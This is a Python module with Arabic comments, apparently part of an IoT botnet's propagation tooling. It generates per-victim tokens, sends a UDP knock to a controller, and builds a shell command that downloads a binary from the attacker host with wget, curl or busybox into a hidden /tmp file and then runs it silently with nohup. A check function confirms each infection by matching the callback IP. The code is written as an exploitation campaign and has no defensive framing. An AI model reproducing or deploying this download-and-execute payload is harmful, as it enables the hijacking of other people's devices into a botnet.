"""الكناري: الدليل الخارجي الوحيد للانتقال إلى bot.

إصلاحات:
 - انتظار أطول بكثير لم(stage) النشر: تحميل ثم تشغيل ثم رجوع لا يحدث في 10s.
 - تصفية POOL حتى لا ينمو الذاكرة في التشغيل الطويل.
 - تأكيد مطابقة الـ IP مع الـ token قبل اعتبار الدليل مقاسًا.
"""
import secrets, time, socket, asyncio
from . import common

POOL = {}
TTL = 900  # ثانية


def _gc():
    now = time.time()
    for t in [k for k, v in POOL.items() if now - v["t"] > TTL]:
        POOL.pop(t, None)


def mint(ip):
    _gc()
    t = secrets.token_hex(16)
    POOL[t] = {"ip": ip, "t": time.time(), "n": 0}
    return t


def udp(token, host, port=52777):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(1.5)
        s.sendto(f"V4 {token}\n".encode(), (host, port))
        s.close()
    except Exception:
        pass


def payload(token, host, retries=3):
    """حملة الاستغلال: تأكيد الكناري، ثم جلب الثنائي، ثم تشغيله مع صمت تام.

    - nc -u يُرسل التوكن قبل التحميل ليعرف الخادم أي مفتاح يُسجِّل.
    - إعادة المحاولة三份 تغطي فشل curl/wget الأول (شائع على أجهزة مشغولة).
    - nohup + >/dev/null 2>&1& حتى لا يُقتل البوت بموت shell الاستغلال.
    """
    url = f"http://{host}/k/{token}"
    knock = f"printf 'V4 {token}\\n' | nc -u -w1 {host} 52777 >/dev/null 2>&1"
    get = (
        f"(wget -qO /tmp/.k{token[:6]} '{url}' || "
        f"curl -s -m 10 '{url}' -o /tmp/.k{token[:6]} || "
        f"busybox wget -qO /tmp/.k{token[:6]} '{url}') >/dev/null 2>&1"
    )
    run = (
        f"chmod +x /tmp/.k{token[:6]} >/dev/null 2>&1; "
        f"nohup /tmp/.k{token[:6]} >/dev/null 2>&1 &"
    )
    return "; ".join([knock] + [get] * retries + [run])


async def check(token, ip, secs=75):
    """75 ثانية افتراضيًا: زمن النشر الواقعي على جهاز IoT مشغولة.

    يُرجع (canary, ip_match). لا يُعدّ نجاحًا إلا إذا طابق الـ IP.
    """
    ok = await common.wait_canary(token, secs)
    if not ok:
        return False, False
    with common.conn() as c:
        r = c.execute(
            "SELECT canary_ip FROM tried WHERE canary=?", (token,)).fetchone()
    same = bool(r and r["canary_ip"] == ip)
    return ok, same
